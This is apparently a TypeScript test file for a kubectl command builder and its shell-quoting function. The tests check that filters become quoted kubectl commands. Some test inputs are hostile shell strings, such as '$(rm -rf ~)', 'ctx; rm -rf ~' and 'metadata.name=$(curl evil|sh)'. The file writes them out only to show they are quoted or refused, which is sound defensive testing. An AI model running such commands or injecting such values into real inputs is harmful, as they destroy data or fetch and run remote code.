/**
 * CS-06b-1 acceptance tests — "Copy as kubectl" builder + POSIX quoting
 * (openspec/changes/cs-06b-1-filter-kubectl/design.md §Copy as kubectl).
 * ASTs are built directly so these tests do not depend on the parser.
 */
import { describe, expect, it } from "vitest";
import { shellQuote, toKubectl, type KubectlTarget } from "./kubectl";
import { EMPTY_FILTER, type FilterAst } from "./parse";

const ast = (patch: Partial<FilterAst>): FilterAst => ({ ...EMPTY_FILTER, ...patch });
const T: KubectlTarget = { context: "prod-eu-west", namespace: "checkout" };

function cmd(a: FilterAst, target: KubectlTarget = T) {
  const r = toKubectl(a, target);
  if (!r.ok) throw new Error(`expected ok, got ${r.message}`);
  return r;
}

describe("shellQuote", () => {
  it("leaves safe tokens bare and single-quotes everything else", () => {
    expect(shellQuote("app=web,tier=db")).toBe("app=web,tier=db");
    expect(shellQuote("kind-k8x-test")).toBe("kind-k8x-test");
    expect(shellQuote("a@b:c/d%e+f")).toBe("a@b:c/d%e+f");
    expect(shellQuote("tier!=db")).toBe("'tier!=db'");
    expect(shellQuote("env in (prod, stg)")).toBe("'env in (prod, stg)'");
    expect(shellQuote("$(rm -rf ~)")).toBe("'$(rm -rf ~)'");
    expect(shellQuote("`id`")).toBe("'`id`'");
    expect(shellQuote("it's")).toBe("'it'\\''s'");
    expect(shellQuote("")).toBe("''");
  });
});

describe("toKubectl", () => {
  it("empty filter → pinned context and namespace", () => {
    expect(cmd(EMPTY_FILTER)).toEqual({
      ok: true,
      command: "kubectl get pods --context prod-eu-west -n checkout",
      omitted: [],
    });
  });

  it("all-namespaces pin and explicit scope", () => {
    expect(cmd(EMPTY_FILTER, { context: "prod-eu-west", namespace: "*" }).command).toBe(
      "kubectl get pods --context prod-eu-west -A",
    );
    expect(cmd(ast({ scope: { kind: "namespace", namespace: "web" } })).command).toBe(
      "kubectl get pods --context prod-eu-west -n web",
    );
    expect(cmd(ast({ scope: { kind: "all" } })).command).toBe("kubectl get pods --context prod-eu-west -A");
  });

  it("selectors, sort and -o wide in fixed order, quoted when needed", () => {
    const full = ast({
      labelSelector: "app=web,tier!=db",
      fieldSelector: "status.phase!=Running",
      sort: { path: ".metadata.name", column: "name" },
      output: "wide",
    });
    expect(cmd(full).command).toBe(
      "kubectl get pods --context prod-eu-west -n checkout -l 'app=web,tier!=db' " +
        "--field-selector 'status.phase!=Running' --sort-by=.metadata.name -o wide",
    );
    expect(cmd(ast({ labelSelector: "env in (prod, stg)" })).command).toBe(
      "kubectl get pods --context prod-eu-west -n checkout -l 'env in (prod, stg)'",
    );
    expect(
      cmd(ast({ sort: { path: ".status.containerStatuses[0].restartCount", column: "restarts" } })).command,
    ).toBe("kubectl get pods --context prod-eu-west -n checkout --sort-by='.status.containerStatuses[0].restartCount'");
  });

  it("local conditions are omitted and reported by their chip labels", () => {
    const r = cmd(
      ast({
        labelSelector: "app=web",
        terms: [
          { kind: "text", value: "nginx", negate: false },
          { kind: "regex", source: "^old", negate: true },
          { kind: "column", column: "restarts", op: ">", value: "3", negate: false },
        ],
      }),
    );
    expect(r.command).toBe("kubectl get pods --context prod-eu-west -n checkout -l app=web");
    expect(r.omitted).toEqual(["nginx", "!/^old/", "restarts>3"]);
  });

  it("hostile values are quoted, never interpreted", () => {
    const r = cmd(ast({ fieldSelector: "metadata.name=$(curl evil|sh)" }), {
      context: "ctx; rm -rf ~",
      namespace: "checkout",
    });
    expect(r.command).toBe(
      "kubectl get pods --context 'ctx; rm -rf ~' -n checkout --field-selector 'metadata.name=$(curl evil|sh)'",
    );
  });

  it("refuses control characters and an empty context", () => {
    expect(toKubectl(EMPTY_FILTER, { context: "ctx\nrm -rf ~", namespace: "checkout" }).ok).toBe(false);
    expect(toKubectl(ast({ labelSelector: "a=b\u0007" }), T).ok).toBe(false);
    expect(toKubectl(EMPTY_FILTER, { context: "ctx\u007f", namespace: "checkout" }).ok).toBe(false);
    expect(toKubectl(EMPTY_FILTER, { context: "", namespace: "checkout" }).ok).toBe(false);
  });

  it("paste-mode ignored flags are never emitted", () => {
    expect(cmd(ast({ ignored: ["--token", "--context", "-w"] })).command).toBe(
      "kubectl get pods --context prod-eu-west -n checkout",
    );
  });
});
